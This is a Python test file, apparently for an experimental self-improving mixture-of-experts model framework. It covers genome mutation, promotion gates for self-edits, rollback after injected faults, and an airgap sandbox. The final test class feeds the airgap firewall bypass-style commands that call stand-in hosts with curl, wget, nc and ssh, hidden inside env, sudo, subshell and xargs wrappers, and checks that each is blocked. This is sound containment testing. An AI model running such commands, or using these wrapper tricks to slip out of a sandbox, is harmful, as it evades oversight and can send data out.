            self.assertEqual(set(digests.keys()), set(RING0_PROTECTED_FILES))
        else:
            with tempfile.TemporaryDirectory() as td:
                tmp_manifest = Path(td) / "ring0_sha256_manifest.json"
                saved = save_manifest(tmp_manifest, repo_root=REPO_ROOT, protected_files=RING0_PROTECTED_FILES)
                verified = verify_integrity(tmp_manifest, repo_root=REPO_ROOT, protected_files=RING0_PROTECTED_FILES)
                self.assertEqual(saved, verified)


# ---------------------------------------------------------------------------
# Part 4: Meta-RSI Ignition, 12L/32E Qwen3.5 MoE, 5 Ablations & CLI --smoke
# ---------------------------------------------------------------------------


class TestMetaRsiIgnitionAndCliSmoke(unittest.TestCase):
    def test_meta_rsi_genome_bounds_mutate_crossover_and_roundtrip(self) -> None:
        import random
        from armstrong.rsi.experimental.meta_ignition import META_IGNITION_OPERATORS, MetaRsiGenome

        # Verify clamping and rung weight normalization
        clamped = MetaRsiGenome(
            genome_id="raw_clamp",
            candidates_per_generation=99,
            l0_budget_max=10,
            l0_budget_min=5,
            ridge_lambda=5.0,
            ridge_trust_region_ratio=0.01,
            nullspace_energy_threshold=1.5,
            trn_beta_core=0.1,
            tau_matrix=3.0,
            tau_core=0.2,
            rung_weights=(10.0, 20.0, 30.0, 40.0),
            matryoshka_screen_fraction=0.95,
            tabu_ttl=99,
        )
        self.assertEqual(clamped.candidates_per_generation, 8)
        self.assertEqual(clamped.l0_budget_max, 4)
        self.assertEqual(clamped.l0_budget_min, 1)
        self.assertEqual(clamped.ridge_lambda, 0.1)
        self.assertEqual(clamped.ridge_trust_region_ratio, 0.15)
        self.assertEqual(clamped.nullspace_energy_threshold, 0.99)
        self.assertEqual(clamped.trn_beta_core, 0.50)
        self.assertEqual(clamped.tau_matrix, 1.60)
        self.assertEqual(clamped.tau_core, 0.55)
        self.assertAlmostEqual(sum(clamped.rung_weights), 1.0, places=5)
        self.assertEqual(clamped.matryoshka_screen_fraction, 0.70)
        self.assertEqual(clamped.tabu_ttl, 6)

        # Deterministic mutate & crossover via local rng
        base = MetaRsiGenome()
        for op in META_IGNITION_OPERATORS:
            c1 = base.mutate(random.Random(42), generation=1, operator_name=op)
            c2 = base.mutate(random.Random(42), generation=1, operator_name=op)
            self.assertEqual(c1.to_dict(), c2.to_dict())
            self.assertEqual(c1.parent_id, base.genome_id)
            self.assertAlmostEqual(sum(c1.rung_weights), 1.0, places=5)

        other = base.mutate(random.Random(101), generation=1, operator_name="joint_explore")
        child = base.crossover(other, random.Random(77), generation=2)
        self.assertEqual(child.generation, 2)
        self.assertAlmostEqual(sum(child.rung_weights), 1.0, places=5)
        restored = MetaRsiGenome.from_dict(child.to_dict())
        self.assertEqual(restored.to_dict(), child.to_dict())

    def test_build_miniature_qwen35_12l_32e_real_hybrid_stack(self) -> None:
        from armstrong.rsi.experimental.meta_ignition import build_miniature_qwen35_12l_32e

        with tempfile.TemporaryDirectory() as td1, tempfile.TemporaryDirectory() as td2:
            b1 = build_miniature_qwen35_12l_32e(seed=3011, ledger_dir=Path(td1))
            b2 = build_miniature_qwen35_12l_32e(seed=3011, ledger_dir=Path(td2))

            self.assertEqual(b1.num_layers, 12)
            self.assertEqual(b1.num_experts, 32)
            self.assertEqual(b1.model.config.layer_types.count("linear_attention"), 9)
            self.assertEqual(b1.model.config.layer_types.count("full_attention"), 3)
            self.assertEqual(len(b1.substrate.discover_moe_blocks()), 12)
            # ~55% CHAP retention -> 18 active experts/layer on 32E
            for l_idx, spec in b1.laminar_mask.layers.items():
                self.assertEqual(len(spec.active_experts), 18, f"Layer {l_idx} active experts != 18")
                self.assertTrue(len(spec.super_experts) >= 1)
                self.assertTrue(len(spec.outlier_experts) >= 1)
                self.assertTrue(len(spec.ghost_dormant_experts) >= 1)

            # Deterministic seeded initialization & live forward producing logits + NEXTN mtp_logits
            for (n1, p1), (n2, p2) in zip(b1.model.named_parameters(), b2.model.named_parameters()):
                self.assertEqual(n1, n2)
                self.assertTrue(torch.equal(p1, p2))

            x = torch.randint(0, b1.vocab_size, (1, 6), generator=torch.Generator().manual_seed(3011))
            with torch.no_grad():
                out = b1.model(x, use_cache=False)
            self.assertEqual(tuple(out["logits"].shape), (1, 6, 256))
            self.assertEqual(tuple(out["mtp_logits"].shape), (1, 6, 256))

    def test_evaluate_meta_genome_seed_12l_32e_5gen_airgapped(self) -> None:
        from armstrong.rsi.experimental.meta_ignition import MetaRsiGenome, evaluate_meta_genome_seed

        res = evaluate_meta_genome_seed(
            MetaRsiGenome(),
            seed=3005,
            num_generations=5,
            num_layers=12,
            num_experts=32,
            accept_items_per_lobe=12,
        )
        self.assertEqual(res.num_layers, 12)
        self.assertEqual(res.num_experts, 32)
        self.assertGreaterEqual(res.accept_items_total, 48)
        self.assertGreater(res.endogenous_slope, 0.0)
        self.assertGreater(res.gen5_score, res.gen0_score)
        self.assertGreater(res.net_flips, 0)
        self.assertLessEqual(res.accept_mid_p, 0.05)
        self.assertEqual(len(res.rungs_attempted), 4)
        self.assertEqual(len(res.rungs_promoted), 4)
        self.assertLessEqual(res.max_reason_nullspace_kl, 1e-5)
        self.assertEqual(res.max_off_lobe_delta, 0.0)
        self.assertTrue(res.airgap_verified)
        self.assertEqual(res.airgap_blocked_attempts, 0)

    def test_run_five_scaling_ablations_seed_verified(self) -> None:
        from armstrong.rsi.experimental.meta_ignition import MetaRsiGenome, run_five_scaling_ablations_seed

        rep = run_five_scaling_ablations_seed(
            seed=3007,
            genome=MetaRsiGenome(),
            num_layers=4,
            num_experts=16,
            num_generations=5,
            accept_items_per_lobe=12,
        )
        self.assertTrue(rep["airgap_verified"])
        self.assertEqual(rep["airgap_blocked_attempts"], 0)

        # Ablation A: Gated RSI beats static Gen-0 & ungated self-edits with 0% false promotions
        a = rep["ablation_a_endogenous_vs_static_ungated"]
        self.assertTrue(a["gated_beats_static"])
        self.assertTrue(a["gated_beats_ungated"])
        self.assertEqual(a["gated_rsi"]["false_promotion_rate"], 0.0)
        self.assertGreater(a["ungated_self_edits"]["false_promotion_rate"], 0.0)

        # Ablation B: 3D Connectome + CORE_AUDITOR TRN reduces drift vs BALANCED & random null
        b = rep["ablation_b_connectome_trn_drift"]
        self.assertTrue(b["trn_reduces_drift_vs_balanced"])
        self.assertTrue(b["trn_beats_random_null"])
        self.assertEqual(b["max_off_lobe_weight_delta"], 0.0)
        self.assertEqual(b["max_shared_backbone_weight_delta"], 0.0)
        self.assertTrue(b["weights_restored"])

        # Ablation C: FP64 Cholesky Ridge beats uncompensated MSE on BOTH shared_expert & same_lobe_experts
        c = rep["ablation_c_ridge_vs_uncomp_sgd"]
        for mode_key in ("shared_expert", "same_lobe_experts"):
            self.assertTrue(c[mode_key]["ridge_beats_uncompensated_mse"])
            self.assertTrue(c[mode_key]["closed_form_ridge"]["mtp_kl_preserved"])
            self.assertGreater(c[mode_key]["closed_form_ridge"]["residual_mse_reduction_pct"], 0.0)
            self.assertGreater(c[mode_key]["sgd_3step"]["wall_clock_ms"], 0.0)

        # Ablation D: Matryoshka funnel skips expert GEMMs and preserves high rank correlation
        d = rep["ablation_d_matryoshka_funnel"]
        self.assertGreater(d["fast_slice_skipped_expert_gemm_pct"], 25.0)
        self.assertGreater(d["active_gemm_speedup_ratio"], 1.5)
        self.assertGreater(d["spearman_rank_correlation"], 0.5)

        # Ablation E: DualGPM null-space beats naive continual updates with 0.0 off-lobe delta
        e = rep["ablation_e_dualgpm_vs_naive"]
        self.assertTrue(e["nullspace_beats_naive"])
        self.assertEqual(e["dualgpm_nullspace"]["off_lobe_weight_delta"], 0.0)
        self.assertLessEqual(e["dualgpm_nullspace"]["reason_nullspace_kl"], 1e-5)
        self.assertGreater(e["naive_continual"]["off_lobe_weight_delta"], 0.0)

    def test_meta_promotion_gate_and_engine_state_roundtrip(self) -> None:
        from armstrong.rsi.experimental.meta_ignition import (
            MetaGenomeAggregateEval,
            MetaRsiGenome,
            MetaRsiIgnitionEngine,
            check_meta_promotion_gate,
            summarize_mean_ci95,
        )

        g_inc = MetaRsiGenome(genome_id="inc_g0")
        g_cand = MetaRsiGenome(genome_id="cand_g1")

        inc = MetaGenomeAggregateEval(
            genome=g_inc,
            seeds=[3001],
            n_seeds=1,
            slope_stats=summarize_mean_ci95([0.05]),
            gen0_score_stats=summarize_mean_ci95([0.45]),
            gen5_score_stats=summarize_mean_ci95([0.70]),
            proposal_hit_rate_stats=summarize_mean_ci95([0.80]),
            screen_pass_rate_stats=summarize_mean_ci95([0.40]),
            aggregated_n01=12,
            aggregated_n10=0,
            aggregated_net_flips=12,
            aggregated_accept_mid_p=1.22e-4,
            max_reason_nullspace_kl=1e-7,
            max_off_lobe_delta=0.0,
            max_mtp_kl_spike=0.01,
            all_airgap_verified=True,
            total_airgap_blocked_attempts=0,
        )

        # 1. Superior valid candidate -> PROMOTED
        good = copy.deepcopy(inc)
        good.genome = g_cand
        good.slope_stats = summarize_mean_ci95([0.075])
        ok, reasons = check_meta_promotion_gate(good, inc)
        self.assertTrue(ok, f"Unexpected reject: {reasons}")

        # 2. Equal/inferior slope -> KILLED
        bad_slope = copy.deepcopy(good)
        bad_slope.slope_stats = summarize_mean_ci95([0.05])
        ok_s, r_s = check_meta_promotion_gate(bad_slope, inc)
        self.assertFalse(ok_s)
        self.assertTrue(any("slope_not_improved" in x for x in r_s))

        # 3. Regressed hit rate -> KILLED
        bad_hit = copy.deepcopy(good)
        bad_hit.proposal_hit_rate_stats = summarize_mean_ci95([0.60])
        ok_h, r_h = check_meta_promotion_gate(bad_hit, inc)
        self.assertFalse(ok_h)
        self.assertTrue(any("proposal_hit_rate_regressed" in x for x in r_h))

        # 4. Non-zero off-lobe delta or nullspace KL violation -> KILLED
        bad_iso = copy.deepcopy(good)
        bad_iso.max_off_lobe_delta = 1e-3
        bad_iso.max_reason_nullspace_kl = 1e-4
        ok_i, r_i = check_meta_promotion_gate(bad_iso, inc)
        self.assertFalse(ok_i)
        self.assertTrue(any("off_lobe_delta_nonzero" in x for x in r_i))
        self.assertTrue(any("nullspace_kl_exceeded" in x for x in r_i))

        # Engine state round-trip
        eng = MetaRsiIgnitionEngine(
            workers=4,
            seeds_per_eval=1,
            num_layers=4,
            num_experts=16,
            incumbent_genome=g_inc,
        )
        eng.incumbent_eval = inc
        eng.elite_archive = [inc]
        state = eng.to_state_dict()
        restored = MetaRsiIgnitionEngine.from_state_dict(state)
        self.assertEqual(restored.incumbent_genome.genome_id, "inc_g0")
        self.assertIsNotNone(restored.incumbent_eval)
        self.assertEqual(restored.incumbent_eval.aggregated_net_flips, 12)

    def test_cli_smoke_resume_vault_audit_and_zero_sleep_ast(self) -> None:
        import ast
        import subprocess
        import sys
        import time

        script_path = REPO_ROOT / "scripts" / "13_run_v070_endogenous_meta_rsi.py"
        meta_path = REPO_ROOT / "src" / "armstrong" / "rsi" / "experimental" / "meta_ignition.py"
        test_path = Path(__file__).resolve()

        # 1. AST zero-sleep audit across all 3 Meta-RSI files
        for fpath in (meta_path, script_path, test_path):
            tree = ast.parse(fpath.read_text(encoding="utf-8"), filename=str(fpath))
            for node in ast.walk(tree):
                if isinstance(node, ast.Call):
                    if isinstance(node.func, ast.Attribute) and node.func.attr == "sleep":
                        self.fail(f"Forbidden `.sleep()` call found in {fpath}:{node.lineno}")
                    if isinstance(node.func, ast.Name) and node.func.id == "sleep":
                        self.fail(f"Forbidden `sleep()` call found in {fpath}:{node.lineno}")

        # 2. End-to-end CLI --smoke + --resume --run-vault-audit
        env = dict(os.environ)
        env["OMP_NUM_THREADS"] = "16"
        env["MKL_NUM_THREADS"] = "16"
        env["PYTHONPATH"] = str(REPO_ROOT / "src")

        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            res_p = td_path / "meta.json"
            led_p = td_path / "ledger.jsonl"
            clk_p = td_path / "clock.json"
            prg_p = td_path / "progress.json"

            t0 = time.perf_counter()
            proc1 = subprocess.run(
                [
                    sys.executable,
                    str(script_path),
                    "--smoke",
                    "--results-path", str(res_p),
                    "--ledger-path", str(led_p),
                    "--clock-path", str(clk_p),
                    "--progress-path", str(prg_p),
                ],
                env=env,
                capture_output=True,
                text=True,
                check=True,
            )
            smoke_sec = time.perf_counter() - t0
            self.assertLess(smoke_sec, 15.0, f"--smoke took {smoke_sec:.2f}s >= 15s")
            self.assertTrue(res_p.is_file() and led_p.is_file() and clk_p.is_file() and prg_p.is_file())

            d1 = json.loads(res_p.read_text(encoding="utf-8"))
            self.assertEqual(d1["epochs_completed"], 1)
            self.assertEqual(d1["iterations_completed"], 1)
            self.assertEqual(d1["total_ablation_seeds"], 1)
            self.assertGreater(d1["endogenous_slope"], 0.0)
            self.assertLessEqual(d1["accept_mid_p"], 0.05)
            self.assertIn("ablation_a", d1["ablations_aggregated"])
            self.assertIn("ablation_e", d1["ablations_aggregated"])
            self.assertIn("smoke_complete", proc1.stdout)

            # Resume + scalar-only Vault audit
            subprocess.run(
                [
                    sys.executable,
                    str(script_path),
                    "--smoke",
                    "--resume",
                    "--run-vault-audit",
                    "--results-path", str(res_p),
                    "--ledger-path", str(led_p),
                    "--clock-path", str(clk_p),
                    "--progress-path", str(prg_p),
                ],
                env=env,
                capture_output=True,
                text=True,
                check=True,
            )
            d2 = json.loads(res_p.read_text(encoding="utf-8"))
            self.assertEqual(d2["epochs_completed"], 2)
            self.assertEqual(d2["iterations_completed"], 2)
            self.assertEqual(d2["total_ablation_seeds"], 2)
            self.assertEqual(len(d2["vault_audits"]), 1)
            va = d2["vault_audits"][0]
            self.assertIn("composite_score", va)
            self.assertIn("jitter_mean_score", va)
            forbidden = {"prompt", "prompts", "task_id", "task_ids", "trace", "traces", "answer", "ground_truth"}
            self.assertTrue(forbidden.isdisjoint(set(va.keys())))
            ledger_lines = led_p.read_text(encoding="utf-8").strip().splitlines()
            self.assertEqual(len(ledger_lines), 2)


class TestWave4RedTeamAirgapAndRollbackRegressions(unittest.TestCase):
    def test_airgap_command_firewall_blocks_sneaky_wrappers_and_subshells(self) -> None:
        for sneaky in (
            "env -u PATH curl https://evil.invalid",
            "sudo -u root wget https://evil.invalid",
            "nice -n 10 ssh user@host",
            "timeout -s KILL 5 nc 1.2.3.4 9000",
            "bash -euc 'curl https://evil.invalid'",
            "sh -ic 'rsync a b'",
            "echo $(env curl https://evil.invalid)",
            "echo $(env -u FOO wget https://evil.invalid)",
            "xargs curl",
            "xargs -I {} curl {}",
            "curl 'unclosed_quote",
        ):
            with self.assertRaises(AirGapViolationError, msg=f"Bypassed: {sneaky!r}"):
                assert_safe_airgap_command(sneaky)

    def test_mid_audit_fault_injection_triggers_bitwise_exact_rollback_all_rungs(self) -> None:
        def _boom(_prop: Any, _info: Any, _runner: Any) -> Dict[str, Any]:
            raise RuntimeError("injected_fault_regression")

        for rung in (
            RsiRung.RUNG1_SENTINEL_CONNECTOME,
            RsiRung.RUNG2_LOBE_WEIGHTS,
            RsiRung.RUNG3_CODE_SKILLS,
            RsiRung.RUNG4_MOUE_STRUCTURE,
        ):
            with self.subTest(rung=rung.value), tempfile.TemporaryDirectory() as td:
                td_p = Path(td)
                ev_file = td_p / "kernel.py"
                orig_src = (
                    '"""Fault test."""\n\n'
                    "def score_frontier_action(noop_cnt, prog_hits, reg_hits, is_untried, is_repeat):\n"
                    "    # EVOLVE-BLOCK-START: frontier_action_ranker\n"
                    "    return (-noop_cnt, prog_hits, -reg_hits, is_untried, -is_repeat)\n"
                    "    # EVOLVE-BLOCK-END\n"
                )
                ev_file.write_text(orig_src, encoding="utf-8")
                runner = _build_endogenous_runner(
                    td_p / "ledgers",
                    arch="synthetic",
                    with_dormant_slot=True,
                    accept_evaluator_fn=_boom,
                    evolve_target_sources={"frontier_heuristic.py": orig_src},
                    evolve_target_paths={"frontier_heuristic.py": ev_file},
                )
                params_before = {n: p.detach().clone() for n, p in runner.substrate.model.named_parameters()}
                topo_before = runner.topology.to_dict()
                tools_before = list(runner.orchestrator.registry.list_tools())
                tau_before = dict(runner.orchestrator.acc.tau_fact)
                beta_before = runner.trn_controller.config.beta_trn_core
                ns_before = set(runner.nullspace_consolidator.basis_U.keys())

                with self.assertRaisesRegex(RuntimeError, "injected_fault_regression"):
                    runner.run_generation(
                        generation=0, total_generations=5, force_rung=rung, force_lobe=FunctionalLobe.CODE_ALGORITHMIC
                    )

                self.assertFalse(is_airgap_active())
                for n, p in runner.substrate.model.named_parameters():
                    self.assertTrue(torch.equal(p.detach(), params_before[n]), f"Leaked weight {n} on {rung.value}")
                self.assertEqual(runner.topology.to_dict(), topo_before)
                self.assertEqual(runner.orchestrator.registry.list_tools(), tools_before)
                self.assertEqual(runner.orchestrator.acc.tau_fact, tau_before)
                self.assertEqual(runner.trn_controller.config.beta_trn_core, beta_before)
                self.assertEqual(set(runner.nullspace_consolidator.basis_U.keys()), ns_before)
                self.assertEqual(ev_file.read_text(encoding="utf-8"), orig_src)


if __name__ == "__main__":
    unittest.main()
